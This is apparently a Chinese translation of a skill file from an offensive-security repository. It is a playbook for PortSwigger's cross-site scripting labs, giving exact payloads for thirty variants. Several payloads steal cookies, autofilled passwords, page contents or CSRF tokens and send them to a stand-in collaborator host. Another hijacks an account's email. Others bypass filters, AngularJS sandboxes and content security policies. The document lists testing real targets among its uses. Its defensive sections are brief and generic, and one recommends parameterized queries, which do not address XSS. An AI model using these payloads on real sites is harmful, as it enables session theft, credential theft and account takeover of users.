---
name: Cross-Site Scripting (XSS) — Complete Deep Dive
title: 跨站脚本（XSS） — 完整深入解析
description: 完整的 PortSwigger 深入解析，针对每一种实验环境变体给出精确的 Payload，包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/xss/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 跨站脚本（XSS） — 完整深入解析

> **深入解析实验手册** — 覆盖每一种 PortSwigger 实验环境变体的精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎 —— 这些确切的技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（在大多数场景下 Community 版也可用）
- 已配置代理的浏览器
- 用于带外（OOB）测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：漏洞利用
- 应用标准的实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞进行串联。

## 实验环境作战手册

### 实验 1：反射型 XSS HTML 上下文 无任何编码 🟢 学徒

```html
<script>alert(1)</script>
```
在搜索参数中注入。无编码 = 直接执行。
---

### 实验 2：存储型 XSS HTML 上下文 无任何编码 🟢 学徒

```html
<!-- 在评论字段中： -->
<script>alert(1)</script>
```
Payload 会持久留存。任何查看该页面的用户都会触发它。
---

### 实验 3：DOM XSS document.write location.search 🟢 学徒

```
"><svg onload=alert(1)>
```
接收点 `document.write()` 会直接写入搜索参数。突破现有标签。
---

### 实验 4：DOM XSS innerHTML location.search 🟢 学徒

```html
<img src=1 onerror=alert(1)>
```
`innerHTML` 不会执行 `<script>`，但确实会执行 `onerror` 这类事件处理器。
---

### 实验 5：DOM XSS jQuery href location.search 🟢 学徒

```
javascript:alert(1)
```
jQuery 会执行 `attr('href', userInput)`。在 `returnPath` 参数中注入 `javascript:` 协议。
---

### 实验 6：DOM XSS jQuery 选择器 hashchange 🟢 学徒

```html
<iframe src="https://TARGET/#" onload="this.src+='<img src=1 onerror=print()>'">
```
jQuery `$()` 选择器会处理 `location.hash` 并据此创建 DOM 元素。
---

### 实验 7：反射型 XSS 属性上下文 尖括号被编码 🟡 从业者

```
" autofocus onfocus=alert(1) x="
```
尖括号被编码，但你处在属性内部。用 `"` 突破，然后添加事件处理器。
---

### 实验 8：存储型 XSS 锚点 href 双引号被编码 🟡 从业者

```
javascript:alert(1)
```
在评论表单的网站字段中。该值会进入 `<a href="VALUE">`。使用 `javascript:` 协议。
---

### 实验 9：反射型 XSS JS 字符串 尖括号被编码 🟡 从业者

```
';alert(1)//
```
你处在 JavaScript 字符串内部。用 `'` 闭合字符串，用 `;` 终止语句，执行代码，并注释掉剩余部分。
---

### 实验 10：DOM XSS document.write select 元素 🟡 从业者

```
product?productId=1&storeId="></select><img src=1 onerror=alert(1)>
```
先闭合 `<select>` 标签，再注入你的 Payload。
---

### 实验 11：DOM XSS AngularJS 表达式 🟡 从业者

```
{{$on.constructor('alert(1)')()}}
```
AngularJS 会求值 `{{ }}` 中的表达式。访问 Function 构造函数以执行任意代码。
---

### 实验 12：反射型 DOM XSS 🟡 从业者

```
\"-alert(1)}//
```
应用对 JSON 响应使用了 `eval()`。绕过反斜杠转义，打破 JSON 字符串，然后注入。
---

### 实验 13：存储型 DOM XSS 🟡 从业者

```
<><img src=1 onerror=alert(1)>
```
`replace()` 函数会剥离 `<>`，但只剥离第一次出现的那一处。添加一对充当牺牲品的 `<>`。
---

### 实验 14：大多数标签与属性被拦截 🟡 从业者

```html
<body onresize=print()>
```
使用 Burp Intruder 模糊测试哪些标签/事件被允许。通过以下方式投递：
```html
<iframe src="https://TARGET/?search=%3Cbody+onresize%3Dprint()%3E" onload=this.style.width='100px'>
```
---

### 实验 15：除自定义标签外所有标签被拦截 🟡 从业者

```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```
自定义标签不会被拦截。使用 `tabindex` + `onfocus` + URL 片段 `#x` 实现自动聚焦。
---

### 实验 16：部分 SVG 标记被允许 🟡 从业者

```html
<svg><animatetransform onbegin=alert(1)>
```
使用 Burp Intruder 进行模糊测试，寻找被允许的 SVG 标签与事件。`animatetransform` + `onbegin` 常常能存活。
---

### 实验 17：canonical link 标签 🟡 从业者

```
'accesskey='x'onclick='alert(1)
```
注入到 canonical `<link>` 标签的属性中。用户必须按下 `ALT+SHIFT+X`（Chrome）才能触发。
---

### 实验 18：JS 字符串 单引号 反斜杠被转义 🟡 从业者

```
</script><script>alert(1)</script>
```
无法逃出字符串？那就改为突破整个 `<script>` 块。
---

### 实验 19：JS 字符串 尖括号与双引号被编码 单引号被转义 🟡 从业者

```
\';alert(1)//
```
应用会把 `'` 转义为 `\'`，但不转义 `\`。你的 `\\` 会抵消他们的 `\`，而 `'` 则闭合字符串。
---

### 实验 20：存储型 onclick 尖括号与双引号被编码 🟡 从业者

```
http://foo?&apos;-alert(1)-&apos;
```
在网站字段中。HTML 实体 `&apos;` 在 `onclick` 属性内会被解码为 `'`。
---

### 实验 21：模板字面量 Unicode 转义 🟡 从业者

```
${alert(1)}
```
在 JS 模板字面量（反引号）内部，`${}` 表达式无论其他转义如何都会被执行。
---

### 实验 22：通过 XSS 窃取 Cookie 🟡 从业者

```html
<script>
fetch('https://BURP-COLLAB.net/?c='+document.cookie);
</script>
```
---

### 实验 23：通过 XSS 捕获密码 🟡 从业者

```html
<input name=username id=username>
<input type=password name=password onchange="fetch('https://BURP-COLLAB.net/?u='+username.value+'&p='+this.value)">
```
浏览器自动填充会填入凭据。当密码管理器填充该字段时，`onchange` 会被触发。
---

### 实验 24：利用 XSS 绕过 CSRF 🟡 从业者

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email=attacker@evil.com')
};
</script>
```
---

### 实验 25：AngularJS 沙箱逃逸 无字符串 🔴 专家

```
toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```
---

### 实验 26：AngularJS 沙箱逃逸 + CSP 🔴 专家

```html
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```
通过以下方式投递：`?search=<input id=x ng-focus=...>#x` + 来自外部页面的点击事件。
---

### 实验 27：事件处理器与 href 被拦截 🔴 专家

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click</text></a>
```
SVG `<animate>` 会在初始渲染之后将 `href` 动态设置为 `javascript:`。
---

### 实验 28：JS URL 部分字符被拦截 🔴 专家

```
javascript:fetch('/x]').then(x=>x.text()).then(x=>fetch('https://COLLAB/?'+x))
```
对受限字符进行 URL 编码。使用 Burp Intruder 测试哪些字符被过滤。
---

### 实验 29：严格 CSP 悬空标记 🔴 专家

```
"><table background='//COLLAB.net?
```
悬空标记会捕获后续的 HTML（包括 CSRF Token）并发送到攻击者服务器。
---

### 实验 30：CSP 绕过 🔴 专家

```html
<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```
利用 CSP 注入：注入一条允许内联脚本的策略指令。
---


## 蓝队检测
- 监控访问日志，寻找异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建能识别通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不起作用时：
1. **识别过滤器**：哪些字符/模式被拦截？
2. **研究绕过方法**：在 GitHub、Twitter、PortSwigger Research 中搜索新技术
3. **大规模模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **串联漏洞**：将两个中危发现组合成一个严重发现
5. **检查编码层次**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过方法说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志，寻找异常的访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 约束各组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger 全部实验环境](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/xss/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
